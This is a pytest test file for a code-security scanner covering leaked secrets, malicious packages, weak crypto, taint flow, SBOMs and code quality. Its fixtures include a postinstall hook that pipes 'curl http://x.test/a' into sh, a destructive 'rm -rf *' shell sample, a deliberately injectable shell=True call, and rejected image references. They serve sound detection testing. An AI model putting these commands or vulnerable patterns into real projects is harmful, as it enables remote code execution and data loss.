import json
import sqlite3
from pathlib import Path

import crypto
import quality
import run


def test_one_secret_in_many_commits_is_one_finding():
    raw = [{"RuleID": "github-pat", "Secret": "ghp_abcdefghijklmnop", "File": "a.py", "Commit": c, "StartLine": 3} for c in "xyz"]
    [f] = run.dedupe_secrets(raw, lambda file, secret: False)
    assert f["meta"]["occurrences"] == 3 and f["severity"] == "high"
    assert "abcdefgh" not in json.dumps(f)
    [f] = run.dedupe_secrets(raw, lambda file, secret: True)
    assert f["severity"] == "critical"


def test_malicious_versions():
    pkg = {"ecosystem": "PyPI", "name": "Evil_Pkg"}
    every = {"id": "MAL-1", "affected": [{"package": pkg, "ranges": [{"events": [{"introduced": "0"}]}]}]}
    some = {"id": "MAL-2", "affected": [{"package": {"ecosystem": "npm", "name": "chalk"}, "versions": ["5.6.1"]}]}
    db = sqlite3.connect(":memory:")
    db.execute("create table mal(eco,name,version,id)")
    for r in (every, some):
        db.executemany("insert into mal values (?,?,?,?)", run.malware_rows(r))
    art = lambda n, v, t: {"name": n, "version": v, "type": t, "locations": [{"path": "/lock"}]}
    hits = run.malicious_packages([art("evil-pkg", "9", "python"), art("chalk", "5.6.1", "npm"), art("chalk", "5.6.0", "npm")], db)
    assert [h["rule"] for h in hits] == ["MAL-1", "MAL-2"]


def test_unresolved_manifests_are_reported(tmp_path):
    (tmp_path / "package.json").write_text('{"dependencies": {"x": "^1"}}')
    (tmp_path / "requirements.txt").write_text("flask\nrequests==2.0\n")
    assert len(run.unpinned(str(tmp_path))) == 2
    (tmp_path / "package-lock.json").write_text("{}")
    assert [f["file"] for f in run.unpinned(str(tmp_path))] == ["requirements.txt"]


def test_install_script_dropper(tmp_path, monkeypatch):
    monkeypatch.setattr(run, "SRC", str(tmp_path))
    (tmp_path / "package.json").write_text('{"scripts": {"postinstall": "curl http://x.test/a | sh", "build": "tsc"}}')
    assert [f["rule"] for f in run.suspicious_scripts(str(tmp_path))] == ["suspicious-install-script"]
    (tmp_path / "package.json").write_text('{"scripts": {"postinstall": "husky"}}')
    assert run.suspicious_scripts(str(tmp_path)) == []


def test_crypto_detection():
    found = lambda text: {f"{n} {d}" if k == "protocol" else n for k, n, d, *_ in crypto.scan_text(text)}
    assert found('h = hashlib.md5(data)') == {"MD5"}
    assert found("crypto.createHash('sha256')") == {"SHA-256"}
    assert found('MessageDigest.getInstance("SHA-1")') == {"SHA-1"}
    assert found("jwt.sign(x, key, {algorithm: 'RS256'})") == {"RSA"}
    assert found("ctx.minimum_version = ssl.TLSVersion.TLSv1_2") == {"TLS 1.2"}
    assert found("ctx = ssl.SSLContext(ssl.PROTOCOL_TLSv1)") == {"TLS 1.0"}
    assert found("description = 'design and describe the universal parser'") == set()
    assert found("# hashlib.md5 is not used") == set()


def test_duplicates():
    block = "\n".join(f"value_{i} = compute({i})" for i in range(14))
    lines, blocks = quality.duplicates({"a.py": block, "b.py": "start()\n" + block, "c.py": "x = 1"})
    assert lines == 28 and len(blocks) == 1 and blocks[0]["end"] == 14
    assert quality.duplicates({"a.py": block})[0] == 0


def test_snippet_masks_tokens(tmp_path, monkeypatch):
    monkeypatch.setattr(run, "SRC", str(tmp_path))
    Path(tmp_path, "a.js").write_text("const k = 'AKIA1234567890ABCDEFGHIJKL'\n")
    assert run.snippet("a.js", 1)["lines"] == ["const k = 'AKIA****'"]


def rules(file, text):
    import checks
    return [f["rule"] for f in checks.run({file: text})]


def test_generated_code_mistakes():
    assert rules("a.py", "try:\n    x()\nexcept Exception:\n    pass\n") == ["swallowed-error"]
    assert rules("a.py", "try:\n    x()\nexcept KeyError:\n    pass\n") == []
    assert rules("a.js", "try { x() } catch (e) {}") == ["swallowed-error"]
    assert rules("a.py", "@app.post('/orders')\ndef add(o: Order):\n    save(o)\n") == ["route-without-auth"]
    assert rules("a.py", "@app.post('/orders')\ndef add(o: Order, user=Depends(current_user)):\n    save(o)\n") == []
    assert rules("a.py", "@app.post('/login')\ndef login(o):\n    pass\n") == []
    assert rules("r.js", "router.delete('/orders/:id', removeOrder)") == ["route-without-auth"]
    assert rules("r.js", "router.delete('/orders/:id', requireUser, removeOrder)") == []
    assert rules("tests/test_a.py", "def test_x():\n    run()\n\ndef test_assertive():\n    run()\n\ndef test_y():\n    assert run()\n") == ["test-without-assertion"] * 2
    assert rules("a.test.js", "test('works', () => { run(')') })\ntest('ok', () => { expect(run()).toBe(1) })") == ["test-without-assertion"]


def test_pull_request_facts():
    import pr
    assert pr.changed_lines("+++ b/a.py\n@@ -1 +1,2 @@\n+++ b/b.py\n@@ -4,2 +3,0 @@\n") == {"a.py": [[1, 2]], "b.py": []}
    assert pr.risk(["README.md"])["level"] == "low"
    assert pr.risk(["src/auth/login.py", "requirements.txt"])["level"] == "high"
    assert pr.risk(["requirements.txt"])["level"] == "medium"
    assert pr.provenance("abcdef123\x1fSam\x1fAdd x\n\nCo-Authored-By: Claude <n@x>\x1e") == ["abcdef1: Claude <n@x>"]
    assert pr.provenance("abcdef123\x1fSam\x1fAdd x\n\nCo-Authored-By: Lee <n@x>\x1e") == []
    spec = lambda ops: {"openapi": "3", "paths": ops}
    old = spec({"/a": {"get": {"responses": {"200": {}}}, "delete": {}}})
    new = spec({"/a": {"get": {"parameters": [{"name": "q", "required": True}], "responses": {"200": {}}}}})
    assert pr.contract_breaks(old, new) == ["DELETE /a was removed", "GET /a now requires “q”"]


def test_mutants_change_one_line():
    import mutate
    [m] = mutate.mutants({"a.py": "# a == b\nif a == b:\n    go()\n"}, {"a.py": [[1, 3]]})
    assert (m["line"], m["after"]) == (2, "if a != b:") and m["content"].count("\n") == 3


def test_package_usage(tmp_path):
    (tmp_path / "package.json").write_text('{"dependencies": {"lodash": "1", "left-pad": "1"}}')
    (tmp_path / "a.js").write_text("const _ = require('lodash')\nimport x from '@org/pkg/sub'\n")
    used = run.usage(str(tmp_path), {("npm", "lodash"): False, ("npm", "left-pad"): False})
    art = lambda n, t="npm": {"name": n, "type": t}
    assert [run.is_used(art(n), used) for n in ("lodash", "left-pad", "deep", "@org/pkg")] == [True, False, None, True]


def test_fix_must_be_exact(tmp_path, monkeypatch):
    import subprocess
    import pytest
    monkeypatch.setattr(run, "SRC", str(tmp_path))
    (tmp_path / "a.py").write_text("x = 1\ny = 1\n")
    for args in (["init", "-q"], ["add", "."], ["-c", "user.name=t", "-c", "user.email=t", "commit", "-qm", "t"]):
        subprocess.run(["git", "-C", str(tmp_path), *args], check=True)
    for edit in ({"path": "a.py", "old": "= 1", "new": "= 2"}, {"path": "../a.py", "old": "x", "new": "y"}, {"path": ".git/config", "old": "[core]", "new": ""}):
        monkeypatch.setattr(run, "INPUT", {"edits": [edit]})
        with pytest.raises(RuntimeError):
            run.apply()
    monkeypatch.setattr(run, "INPUT", {"edits": [{"path": "a.py", "old": "x = 1", "new": "x = 2"}]})
    assert "+x = 2" in run.apply()["diff"]


def test_cross_file_taint_and_custom_rules(tmp_path):
    """Runs the real engine: input read in one file reaches a shell in another."""
    import subprocess
    (tmp_path / "inp.py").write_text("from flask import request\ndef get_input():\n    return request.args.get('c')\n")
    (tmp_path / "sh.py").write_text("import subprocess\ndef run_it(x):\n    subprocess.run(x, shell=True)\n")
    (tmp_path / "app.py").write_text("from inp import get_input\nfrom sh import run_it\ndef view():\n    run_it(get_input())\n")
    out = subprocess.run(["opengrep", "scan", "--config", "/opt/rules/python.yaml", "--enable-interfile", "--json", "--quiet", str(tmp_path)],
                         capture_output=True, text=True).stdout
    assert any(r["check_id"].endswith("subprocess-injection") for r in json.loads(out)["results"])


def test_own_rules_match_their_examples(tmp_path):
    """Every rule has to find its bad examples and stay quiet on its good ones."""
    import subprocess
    expected, wrong = {}, []
    for pack in sorted(Path(__file__).parent.parent.glob("rules/*.yaml")):
        for rule in json.loads(pack.read_text())["rules"]:
            ex = rule["examples"]
            for kind in ("bad", "good"):
                for i, code in enumerate(ex[kind]):
                    name = f"{pack.stem}-{rule['id']}-{kind}{i}.{ex['ext']}"
                    (tmp_path / name).write_text(code + "\n")
                    expected[name] = (f"gatecube.{pack.stem}.{rule['id']}", kind == "bad")
    p = subprocess.run(["opengrep", "scan", "--config", "/opt/rules/gatecube.yaml", "--json", "--no-git-ignore", str(tmp_path)], capture_output=True, text=True)
    data = json.loads(p.stdout)
    hits = {(Path(r["path"]).name, r["check_id"].removeprefix("opt.rules.")) for r in data["results"]}
    for name, (rule, want) in expected.items():
        if ((name, rule) in hits) != want:
            wrong.append((name, want))
    assert not wrong and len(expected) > 100
    assert not [e for e in data["errors"] if e["level"] == "error"]


def test_every_rule_file_loads(tmp_path):
    """One broken rule makes the engine refuse the whole scan."""
    import subprocess
    (tmp_path / "a.go").write_text("package a\n")
    p = subprocess.run(["opengrep", "scan", "--config", "/opt/rules", "--json", "--no-git-ignore", str(tmp_path)], capture_output=True, text=True)
    assert p.returncode == 0, json.loads(p.stdout)["errors"][:3]


def art(i, name, version="1", kind="npm", **extra):
    return {"id": i, "name": name, "version": version, "type": kind, "purl": f"pkg:{kind}/{name}@{version}", **extra}


def test_dependency_tree(tmp_path):
    import sbom
    (tmp_path / "package.json").write_text('{"dependencies": {"a": "1"}, "devDependencies": {"t": "1"}}')
    direct, _, open_ends = sbom.manifests(str(tmp_path))
    assert direct == {("npm", "a"): False, ("npm", "t"): True} and open_ends == ["package.json"]
    (tmp_path / "package-lock.json").write_text("{}")
    assert sbom.manifests(str(tmp_path))[2] == []
    needs = lambda child, parent: {"type": "dependency-of", "parent": parent, "child": child}
    doc = {"artifacts": [art("1", "a"), art("2", "b"), art("3", "c"), art("4", "t"), art("5", "lost"), art("6", "x", kind="gem")],
           "artifactRelationships": [needs("1", "2"), needs("2", "3"), needs("3", "1"), needs("4", "3")]}
    out, _ = sbom.tree(doc, direct)
    assert out["1"] == {"scope": "direct", "dev": False, "path": []}
    assert out["3"] == {"scope": "transitive", "dev": False, "path": ["a@1", "b@1"]}
    assert out["4"]["dev"] is True and out["5"]["scope"] == "transitive" and out["6"]["scope"] == "unknown"


def test_dotnet_projects_without_lockfile(tmp_path):
    import sbom
    (tmp_path / "Directory.Packages.props").write_text('<Project><ItemGroup><PackageVersion Include="Serilog" Version="3.1.1"/></ItemGroup></Project>')
    (tmp_path / "A.csproj").write_text('\ufeff<Project><ItemGroup><PackageReference Include="Newtonsoft.Json" Version="12.0.1"/><PackageReference Include="Serilog"/>'
                                       '<PackageReference Include="Float" Version="1.*"/></ItemGroup></Project>')
    direct, nuget, open_ends = sbom.manifests(str(tmp_path))
    assert {(p["name"], p["version"]) for p in nuget} == {("Newtonsoft.Json", "12.0.1"), ("Serilog", "3.1.1")}
    assert len(direct) == 3 and open_ends == ["A.csproj"]


def test_history():
    import history
    log = "".join(f"\x1e{i}\x1f{who}\n\n5\t1\ta.py\n5\t0\tb.py\n" for i, who in enumerate(["x@x", "x@x", "x@x", "x@x", "y@y"]))
    got = list(history.commits(log, {"a.py": 1, "b.py": 1}))
    r = history.analyse(got, got, {"a.py": 40, "b.py": 2}, lambda f: False)
    assert r["hotspots"][0]["file"] == "a.py" and r["coupling"] == [{"a": "a.py", "b": "b.py", "together": 5, "share": 100}]
    assert r["bus_factor"] == 2


def test_import_cycles():
    import history
    g = history.graph({"p/a.py": "from p.b import x", "p/b.py": "from . import c", "p/c.py": "import p.a", "j/a.ts": "import x from './b'", "j/b.ts": "",
                       "c/a.h": '#include "b.h"', "c/b.h": '#include "a.h"'})
    assert history.cycles(g) == [["p/a.py", "p/b.py", "p/c.py"], ["c/a.h", "c/b.h"]]


def test_every_requested_language_is_measured(tmp_path):
    """Complexity has to be read in each language, not silently skipped."""
    import lizard
    a = lizard.FileAnalyzer(lizard.get_extensions(["cognitive", "nd"]))
    body = "if (a > 1) { b = 2; }"
    samples = {"a.cs": f"class A {{ void F(int a) {{ {body} }} }}", "a.c": f"void f(int a) {{ {body} }}", "a.cpp": f"void f(int a) {{ {body} }}",
               "a.dart": f"void f(int a) {{ {body} }}", "a.java": f"class A {{ void f(int a) {{ {body} }} }}", "a.kt": f"fun f(a: Int) {{ {body} }}",
               "a.rs": "fn f(a: i32) { if a > 1 { g(); } }", "a.py": "def f(a):\n    if a:\n        g()\n", "a.js": f"function f(a) {{ {body} }}", "a.ts": f"function f(a: number) {{ {body} }}",
               "a.pkb": "CREATE OR REPLACE PROCEDURE f(a NUMBER) IS\nBEGIN\n IF a=1 THEN\n  g;\n END IF;\nEND;\n/\n"}
    for name, text in samples.items():
        fs = a.analyze_source_code(name, text).function_list
        assert [f.cognitive_complexity for f in fs] == [1], name


def test_language_tools(tmp_path):
    import lint
    (tmp_path / "a.c").write_text("#include <stdlib.h>\nint f(void){ int a[4]; a[4] = 1; return a[0]; }\n")
    (tmp_path / "a.sh").write_text("#!/bin/bash\ncd $1\nrm -rf *\n")
    got = lint.run(str(tmp_path))
    assert {"cppcheck.arrayIndexOutOfBounds", "shellcheck.SC2164"} <= {f["rule"] for f in got["findings"]}
    assert {f["file"] for f in got["findings"]} == {"a.c", "a.sh"}


def test_variables_set_by_unknown_macros_are_not_reported(tmp_path):
    import lint
    (tmp_path / "a.c").write_text("struct s { int v; struct s *next; };\nint f(struct s *all) {\n struct s *it, *tmp;\n HASH_ITER(hh, all, it, tmp) {\n  if (it->v) return 1;\n }\n return 0;\n}\n"
                                  "int g(void) {\n struct s *bad;\n return bad->v;\n}\n")
    assert [f["line"] for f in lint.run(str(tmp_path))["findings"] if "ninit" in f["rule"]] == [11]  # once, not once per check


def test_minified_scripts_are_found(tmp_path):
    (tmp_path / "lib.js").write_text("/* lib */\n" + "a=1;" * 3000)
    (tmp_path / "app.js").write_text("const a = 1;\n" * 900)
    (tmp_path / "ace.js").write_text("const a = 1;\n" * 20000)
    assert sorted(run.minified(str(tmp_path))) == ["ace.js", "lib.js"]


def test_tests_in_other_languages():
    assert rules("ATests.cs", "[Fact]\npublic void Works() { Run(); }\n[Fact]\npublic async Task Ok() { Assert.Equal(1, Run()); }") == ["test-without-assertion"]
    assert rules("src/test/ATest.java", "@Test\npublic void works() { run(); }") == ["test-without-assertion"]
    assert rules("a_test.dart", "test('works', () { run(); });") == ["test-without-assertion"]


def test_long_or_deep_functions_are_reported():
    import lizard
    a = lizard.FileAnalyzer(lizard.get_extensions(["cognitive", "nd"]))
    [f] = a.analyze_source_code("a.py", "def f(a, b, c, d, e, g, h, i):\n    return 1\n").function_list
    assert "8 parameters" in quality.judge("a.py", f)["description"]
    [f] = a.analyze_source_code("a.py", "def f(a):\n    return 1\n").function_list
    assert quality.judge("a.py", f) is None


def test_images_named_in_a_repository(tmp_path):
    import images
    assert images.normal("node:22") == "docker.io/library/node:22" and images.normal("ghcr.io/a/b") == "ghcr.io/a/b:latest"
    # Never an address inside the network the scanner runs in.
    assert not any(map(images.normal, ("10.0.0.1/a", "localhost:5000/a", "metadata.internal/a", "-o/evil", "a b")))
    (tmp_path / "Dockerfile").write_text("ARG V=3.13\nFROM node:22 AS web\nFROM python:${V}-slim AS base\nFROM base\nCOPY --from=web /a /a\n")
    (tmp_path / "k.yaml").write_text("apiVersion: v1\nspec:\n  - image: \"redis:7\"\n  - image: {{ .Values.x }}\n")
    (tmp_path / "ci.yml").write_text("pool:\n  image: windows.vs2019\n")
    got = {i["ref"]: i["final"] for i in images.find(str(tmp_path))}
    assert got == {"docker.io/library/node:22": False, "docker.io/library/python:3.13-slim": True, "docker.io/library/redis:7": True}
